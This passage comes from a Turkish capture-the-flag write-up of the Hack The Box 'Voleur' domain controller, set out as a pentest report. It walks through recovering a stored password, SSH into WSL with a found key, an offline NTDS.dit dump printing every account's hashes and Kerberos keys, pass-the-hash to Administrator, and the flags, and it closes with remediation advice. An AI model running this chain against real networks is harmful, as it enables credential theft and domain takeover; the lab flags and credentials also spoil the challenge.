Flags       : 0x00000030 (CRED_FLAGS_REQUIRE_CONFIRMATION|CRED_FLAGS_WILDCARD_MATCH)
Persist     : 0x00000003 (CRED_PERSIST_ENTERPRISE)
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=Jezzas_Account
Description :
Unknown     :
Username    : jeremy.combs
Unknown     : qT3V9pLXyN7W4m
```

**Etki:** `Todd.Wolfe`, muhtemelen kendi işlerini daha önce `Jeremy.Combs` adına yürütmek için bu kimlik bilgisini Windows Credential Manager'a kaydetmiş ("Jezzas_Account" hedef adı ipucu veriyor). Elde edilen kimlik bilgisi: **`jeremy.combs:qT3V9pLXyN7W4m`**

---

### 4.10 Bulgu #8 — Jeremy.Combs Üzerinden SSH Private Key ve WSL İpucu

```bash
evil-winrm -i dc.voleur.htb -r voleur.htb
```
*(jeremy.combs kimlik bilgileriyle — Kerberos ccache üretilip kullanıldı)*

```text
*Evil-WinRM* PS C:\Users\jeremy.combs\Documents> cd ../../..
*Evil-WinRM* PS C:\> cd IT
*Evil-WinRM* PS C:\IT> LS

    Directory: C:\IT

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         1/29/2025   1:40 AM                First-Line Support
d-----         1/29/2025   7:13 AM                Second-Line Support
d-----         1/30/2025   8:11 AM                Third-Line Support

*Evil-WinRM* PS C:\IT> cd "Third-Line Support"
*Evil-WinRM* PS C:\IT\Third-Line Support> ls

    Directory: C:\IT\Third-Line Support

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         1/30/2025   8:11 AM                Backups
-a----         1/30/2025   8:10 AM           2602 id_rsa
-a----         1/30/2025   8:07 AM            186 Note.txt.txt

*Evil-WinRM* PS C:\IT\Third-Line Support> cat Note.txt.txt
```
```text
Jeremy,

I've had enough of Windows Backup! I've part configured WSL to see if we can utilize any of the backup tools from Linux.

Please see what you can set up.

Thanks,
Admin
```

**Etki:** Bu not, nmap'in başında gördüğümüz "Windows + Linux" OS tespitini tamamen açıklıyor — DC'de bir **WSL (Windows Subsystem for Linux)** örneği, yedekleme araçlarını çalıştırmak için kurulmuş. `id_rsa` dosyası muhtemelen bu WSL ortamına SSH ile bağlanmak için kullanılıyor.

```powershell
downloads id_rsa
```
```text
Info: Downloading C:\IT\Third-Line Support\id_rsa to id_rsa
Info: Download successful!
```

---

### 4.11 Bulgu #9 — SSH ile WSL'e Erişim ve Yedek Dosyalarının Keşfi

```bash
chmod 600 id_rsa
ssh -i id_rsa svc_backup@dc.voleur.htb -p 2222
```
```text
Welcome to Ubuntu 20.04 LTS (GNU/Linux 4.4.0-20348-Microsoft x86_64)
...
svc_backup@DC:~$ whoami
svc_backup
```

**Neden bu private key çalıştı:** `id_rsa`, `svc_backup` kullanıcısının WSL ortamındaki `~/.ssh/authorized_keys`'ine karşılık gelen private key — Windows tarafında bir dosya olarak bırakılmış olması, WSL'in Windows dosya sistemine (`C:\IT\...`) erişiminin olduğunu ve muhtemelen admin'in anahtarı oraya kopyaladığını gösteriyor.

```bash
svc_backup@DC:/mnt/c/IT/Third-Line Support/Backups$ ls -la
```
```text
total 0
drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025  .
drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025  ..
drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025 'Active Directory'
drwxrwxrwx 1 svc_backup svc_backup 4096 Jan 30  2025  registry
```

```bash
svc_backup@DC:/mnt/c/IT/Third-Line Support/Backups$ ls -la "Active Directory"
```
```text
total 24592
-rwxrwxrwx 1 svc_backup svc_backup 25165824 Jan 30  2025 ntds.dit
-rwxrwxrwx 1 svc_backup svc_backup    16384 Jan 30  2025 ntds.jfm
```

```bash
svc_backup@DC:/mnt/c/IT/Third-Line Support/Backups$ ls -la registry
```
```text
total 17952
-rwxrwxrwx 1 svc_backup svc_backup    32768 Jan 30  2025 SECURITY
-rwxrwxrwx 1 svc_backup svc_backup 18350080 Jan 30  2025 SYSTEM
```

**Etki:** `/mnt/c/...` yolu, WSL'in Windows C: sürücüsüne **tam erişimi olduğunu** gösteriyor ve orada **tüm Active Directory veritabanının (NTDS.dit) ve ilgili registry hive'larının (SYSTEM, SECURITY) yedeği** bulunuyor — bu üç dosya bir araya geldiğinde domaindeki **tüm hesapların parola hash'lerini offline olarak çıkarmak** için yeterli.

---

### 4.12 Bulgu #10 — NTDS.dit Offline Dump ile Tüm Domain Hash'lerinin Ele Geçirilmesi

```bash
scp -i id_rsa -P 2222 -r "svc_backup@dc.voleur.htb:/mnt/c/IT/Third-Line Support/Backups/*" .
```
```text
ntds.dit    100%   24MB   3.0MB/s   00:08
ntds.jfm    100%   16KB  42.6KB/s   00:00
SECURITY    100%   32KB  86.2KB/s   00:00
SYSTEM      100%   18MB   1.6MB/s   00:11
```

```bash
impacket-secretsdump -ntds "Active Directory/ntds.dit" -system registry/SYSTEM -security registry/SECURITY LOCAL
```

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0xbbdd1a32433b87bcc9b875321b883d2d
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
$MACHINE.ACC:plain_password_hex:759d6c7b27b4c7c4feda8909bc656985b457ea8d7cee9e0be67971bcb648008804103df46ed40750e8d3be1a84b89be42a27e7c0e2d0f6437f8b3044e840735f37ba5359abae5fca8fe78959b667cd5a68f2a569b657ee43f9931e2fff61f9a6f2e239e384ec65e9e64e72c503bd86371ac800eb66d67f1bed955b3cf4fe7c46fca764fb98f5be358b62a9b02057f0eb5a17c1d67170dda9514d11f065accac76de1ccdb1dae5ead8aa58c639b69217c4287f3228a746b4e8fd56aea32e2e8172fbc19d2c8d8b16fc56b469d7b7b94db5cc967b9ea9d76cc7883ff2c854f76918562baacad873958a7964082c58287e2
$MACHINE.ACC: aad3b435b51404eeaad3b435b51404ee:d5db085d469e3181935d311b72634d77
[*] DPAPI_SYSTEM
dpapi_machinekey:0x5d117895b83add68c59c7c48bb6db5923519f436
dpapi_userkey:0xdce451c1fdc323ee07272945e3e0013d5a07d1c3
[*] NL$KM
 0000   06 6A DC 3B AE F7 34 91  73 0F 6C E0 55 FE A3 FF   .j.;..4.s.l.U...
 0010   30 31 90 0A E7 C6 12 01  08 5A D0 1E A5 BB D2 37   01.......Z.....7
 0020   61 C3 FA 0D AF C9 94 4A  01 75 53 04 46 66 0A AC   a......J.uS.Ff..
 0030   D8 99 1F D3 BE 53 0C CF  6E 2A 4E 74 F2 E9 F2 EB   .....S..n*Nt....
NL$KM:066adc3baef73491730f6ce055fea3ff3031900ae7c61201085ad01ea5bbd23761c3fa0dafc9944a0175530446660aacd8991fd3be530ccf6e2a4e74f2e9f2eb
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 898238e1ccd2ac0016a18c53f4569f40
[*] Reading and decrypting hashes from Active Directory/ntds.dit
Administrator:500:aad3b435b51404eeaad3b435b51404ee:e656e07c56d831611b577b160b259ad2:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DC$:1000:aad3b435b51404eeaad3b435b51404ee:d5db085d469e3181935d311b72634d77:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5aeef2c641148f9173d663be744e323c:::
voleur.htb\ryan.naylor:1103:aad3b435b51404eeaad3b435b51404ee:3988a78c5a072b0a84065a809976ef16:::
voleur.htb\marie.bryant:1104:aad3b435b51404eeaad3b435b51404ee:53978ec648d3670b1b83dd0b5052d5f8:::
voleur.htb\lacey.miller:1105:aad3b435b51404eeaad3b435b51404ee:2ecfe5b9b7e1aa2df942dc108f749dd3:::
voleur.htb\svc_ldap:1106:aad3b435b51404eeaad3b435b51404ee:0493398c124f7af8c1184f9dd80c1307:::
voleur.htb\svc_backup:1107:aad3b435b51404eeaad3b435b51404ee:f44fe33f650443235b2798c72027c573:::
voleur.htb\svc_iis:1108:aad3b435b51404eeaad3b435b51404ee:246566da92d43a35bdea2b0c18c89410:::
voleur.htb\jeremy.combs:1109:aad3b435b51404eeaad3b435b51404ee:7b4c3ae2cbd5d74b7055b7f64c0b3b4c:::
voleur.htb\svc_winrm:1601:aad3b435b51404eeaad3b435b51404ee:5d7e37717757433b4780079ee9b1d421:::
[*] Kerberos keys from Active Directory/ntds.dit
Administrator:aes256-cts-hmac-sha1-96:f577668d58955ab962be9a489c032f06d84f3b66cc05de37716cac917acbeebb
Administrator:aes128-cts-hmac-sha1-96:38af4c8667c90d19b286c7af861b10cc
Administrator:des-cbc-md5:459d836b9edcd6b0
DC$:aes256-cts-hmac-sha1-96:65d713fde9ec5e1b1fd9144ebddb43221123c44e00c9dacd8bfc2cc7b00908b7
DC$:aes128-cts-hmac-sha1-96:fa76ee3b2757db16b99ffa087f451782
DC$:des-cbc-md5:64e05b6d1abff1c8
krbtgt:aes256-cts-hmac-sha1-96:2500eceb45dd5d23a2e98487ae528beb0b6f3712f243eeb0134e7d0b5b25b145
krbtgt:aes128-cts-hmac-sha1-96:04e5e22b0af794abb2402c97d535c211
krbtgt:des-cbc-md5:34ae31d073f86d20
voleur.htb\ryan.naylor:aes256-cts-hmac-sha1-96:0923b1bd1e31a3e62bb3a55c74743ae76d27b296220b6899073cc457191fdc74
voleur.htb\ryan.naylor:aes128-cts-hmac-sha1-96:6417577cdfc92003ade09833a87aa2d1
voleur.htb\ryan.naylor:des-cbc-md5:4376f7917a197a5b
voleur.htb\marie.bryant:aes256-cts-hmac-sha1-96:d8cb903cf9da9edd3f7b98cfcdb3d36fc3b5ad8f6f85ba816cc05e8b8795b15d
voleur.htb\marie.bryant:aes128-cts-hmac-sha1-96:a65a1d9383e664e82f74835d5953410f
voleur.htb\marie.bryant:des-cbc-md5:cdf1492604d3a220
voleur.htb\lacey.miller:aes256-cts-hmac-sha1-96:1b71b8173a25092bcd772f41d3a87aec938b319d6168c60fd433be52ee1ad9e9
voleur.htb\lacey.miller:aes128-cts-hmac-sha1-96:aa4ac73ae6f67d1ab538addadef53066
voleur.htb\lacey.miller:des-cbc-md5:6eef922076ba7675
voleur.htb\svc_ldap:aes256-cts-hmac-sha1-96:2f1281f5992200abb7adad44a91fa06e91185adda6d18bac73cbf0b8dfaa5910
voleur.htb\svc_ldap:aes128-cts-hmac-sha1-96:7841f6f3e4fe9fdff6ba8c36e8edb69f
voleur.htb\svc_ldap:des-cbc-md5:1ab0fbfeeaef5776
voleur.htb\svc_backup:aes256-cts-hmac-sha1-96:c0e9b919f92f8d14a7948bf3054a7988d6d01324813a69181cc44bb5d409786f
voleur.htb\svc_backup:aes128-cts-hmac-sha1-96:d6e19577c07b71eb8de65ec051cf4ddd
voleur.htb\svc_backup:des-cbc-md5:7ab513f8ab7f765e
voleur.htb\svc_iis:aes256-cts-hmac-sha1-96:77f1ce6c111fb2e712d814cdf8023f4e9c168841a706acacbaff4c4ecc772258
voleur.htb\svc_iis:aes128-cts-hmac-sha1-96:265363402ca1d4c6bd230f67137c1395
voleur.htb\svc_iis:des-cbc-md5:70ce25431c577f92
voleur.htb\jeremy.combs:aes256-cts-hmac-sha1-96:8bbb5ef576ea115a5d36348f7aa1a5e4ea70f7e74cd77c07aee3e9760557baa0
voleur.htb\jeremy.combs:aes128-cts-hmac-sha1-96:b70ef221c7ea1b59a4cfca2d857f8a27
voleur.htb\jeremy.combs:des-cbc-md5:192f702abff75257
voleur.htb\svc_winrm:aes256-cts-hmac-sha1-96:6285ca8b7770d08d625e437ee8a4e7ee6994eccc579276a24387470eaddce114
voleur.htb\svc_winrm:aes128-cts-hmac-sha1-96:f21998eb094707a8a3bac122cb80b831
voleur.htb\svc_winrm:des-cbc-md5:32b61fb92a7010ab
[*] Cleaning up...
```

**Neden `-ntds ... -system ... -security ... LOCAL` (offline mod):** Hedef hesabımız olan `jeremy.combs`/`svc_backup` ile canlı bir DCSync yapmıyoruz — elimizde zaten **dosya olarak** NTDS.dit ve registry hive'ları var, bu yüzden `secretsdump`'ı canlı bir hedefe bağlanmadan, tamamen **offline** olarak bu dosyalar üzerinde çalıştırıyoruz. `LOCAL` anahtar kelimesi bunu belirtiyor.

**Elde edilen kritik veri — Administrator NTLM hash:** `e656e07c56d831611b577b160b259ad2`

---

### 4.13 Pass-the-Hash ve Root Flag

```bash
evil-winrm -i dc.voleur.htb -u 'Administrator' -H 'e656e07c56d831611b577b160b259ad2'
```
```text
Evil-WinRM shell v3.9
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\> ls

Error: An error of type ArgumentError happened, message is unknown type: 2061232681

Error: Exiting with code 1
```

**Neden bu hata önemli:** Bu, kimlik doğrulamanın başarılı olduğunu ama `evil-winrm`'in Ruby WinRM kütüphanesinin, bu ortamdaki belirli bir yanıt tipini (muhtemelen Kerberos-only ortamın döndürdüğü bir veri formatı) ayrıştıramadığı bilinen bir **araç kısıtlaması**. Saldırı başarısız değil — sadece bu spesifik araç/protokol kombinasyonu bu ortamda tam uyumlu çalışmıyor.

**Pivot — `nxc`'nin `wmiexec` modülü ile komut çalıştırma:**
```bash
nxc smb dc.voleur.htb -u 'Administrator' -H 'e656e07c56d831611b577b160b259ad2' -k -x 'whoami'
```
```text
SMB         dc.voleur.htb   445    dc               [+] voleur.htb\Administrator:e656e07c56d831611b577b160b259ad2 (Pwn3d!)
SMB         dc.voleur.htb   445    dc               [+] Executed command via wmiexec
SMB         dc.voleur.htb   445    dc               voleur\administrator
```

```bash
nxc smb dc.voleur.htb -u 'Administrator' -H 'e656e07c56d831611b577b160b259ad2' -k -x 'type C:\Users\Administrator\Desktop\root.txt'
```
```text
SMB         dc.voleur.htb   445    dc               [+] voleur.htb\Administrator:e656e07c56d831611b577b160b259ad2 (Pwn3d!)
SMB         dc.voleur.htb   445    dc               [+] Executed command via wmiexec
SMB         dc.voleur.htb   445    dc               73b37b480acca58adcf53755cce6e7ed
```

> `PowerShell -c "Get-Content ..."` ile aynı sonuç tekrar doğrulandı — tutarlı root flag.

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | NTLM devre dışı, Kerberos-only (bilgi amaçlı) | Araç/protokol seçimini etkiledi, güvenlik açığı değil |
| 2 | Parola korumalı Excel dosyası (zayıf parola) | Birden fazla servis hesabı parolasının sızması |
| 3 | svc_ldap'ın svc_winrm üzerinde SPN yazma hakkı | Targeted Kerberoasting ile svc_winrm'in ele geçirilmesi (User Flag) |
| 4 | svc_ldap'ın silinmiş nesneleri geri yükleyebilmesi | Todd.Wolfe hesabının ve arşivlenmiş profilinin erişilebilir hale gelmesi |
| 5 | DPAPI ile saklanan domain kimlik bilgisi | Jeremy.Combs hesabının ele geçirilmesi |
| 6 | WSL'de Windows C: sürücüsüne tam erişim + NTDS.dit yedeği | Domaindeki tüm hesap hash'lerinin offline dökümü |
| 7 | Pass-the-Hash | Domain Controller'da tam yönetici kontrolü (Root Flag) |

**Genel Sonuç:** Bu angajman, tek bir büyük zafiyetten değil, **birbirine zincirlenmiş yedi farklı orta seviye zayıflıktan** oluşuyor — belge güvenliği, ACL yönetimi, AD nesne yaşam döngüsü, DPAPI ve yedekleme dosyası erişim kontrolü. Her biri tek başına "kritik" sayılmayabilir, ama zincirlendiğinde Domain Admin'e ulaşıyor.

---

## 6. Remediation / Mitigation Önerileri

1. **Ofis Belgesi Parola Politikası:** Hassas bilgi içeren Excel/Word dosyalarının parolaları güçlü ve rastgele olmalı; mümkünse belge şifrelemesi yerine erişim kontrolü (paylaşım izinleri) birincil koruma olarak kullanılmalı.
2. **Servis Hesabı Parolalarının Belgelerde Saklanmaması:** `Access_Review.xlsx` gibi dosyalarda servis hesabı parolalarının düz metin tutulması tamamen yasaklanmalı; bir secrets management çözümü kullanılmalı.
3. **SPN Yazma Haklarının Kısıtlanması:** `servicePrincipalName` özniteliğini değiştirme hakkı yalnızca gerçekten gerekli olan hesaplara (ör. yönetim/otomasyon hesapları) verilmeli; bu hak sıradan servis hesaplarından kaldırılmalı.
4. **AdminSDHolder/SDProp Farkındalığı:** Güvenlik ekipleri, korumalı gruplar üzerinde görünen ACL haklarının SDProp tarafından periyodik olarak sıfırlanabileceğini bilmeli, ancak bu haklar yine de **BloodHound taramalarında tespit edilip kaldırılmalı** — SDProp bir güvenlik kontrolü değil, yan etkisi olan bir bakım mekanizmasıdır.
5. **Silinmiş Nesnelerin Geri Yükleme Yetkisi:** `Deleted Objects` container'ı üzerinde geri yükleme hakkı son derece kısıtlı tutulmalı; bir hesap "silindiğinde" bu işlemin kalıcı ve geri alınamaz olduğu varsayılmamalı, düzenli tombstone temizliği (garbage collection) politikaları gözden geçirilmeli.
6. **DPAPI Kimlik Bilgisi Temizliği:** Kullanıcı hesapları devre dışı bırakılırken/silinirken, arşivlenen profillerdeki Credential Manager girdileri de temizlenmeli; DPAPI master key dosyaları kalıcı silinmeli.
7. **Yedekleme Dosyası Erişim Kontrolü:** NTDS.dit, SYSTEM, SECURITY gibi son derece hassas yedekleme dosyaları **asla** genel erişime açık (world-writable/readable) dizinlerde veya WSL gibi erişimi daha az denetlenen alt sistemlerde bırakılmamalı; bu dosyalar şifrelenmiş ve erişimi loglanan ayrı bir yedekleme altyapısında saklanmalı.
8. **WSL Kullanımının Denetlenmesi:** Domain Controller'larda WSL gibi ek işletim sistemi bileşenlerinin çalıştırılması, saldırı yüzeyini genişlettiği için güvenlik politikasıyla **yasaklanmalı**; DC'ler mümkün olduğunca minimal ve tek-amaçlı tutulmalı.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `impacket (getTGT, smbclient, GetNPUsers, dpapi, secretsdump)`, `office2john`, `john (JtR)`, `msoffcrypto-tool`, `openpyxl`, `bloodyAD`, `hashcat`, `evil-winrm`, `RunasCs.exe`, `ssh`/`scp`

### B. Flags

**User Flag:** `f90e3f90b23ddf5964cad9fbdc918aea`
**Root Flag:** `73b37b480acca58adcf53755cce6e7ed`
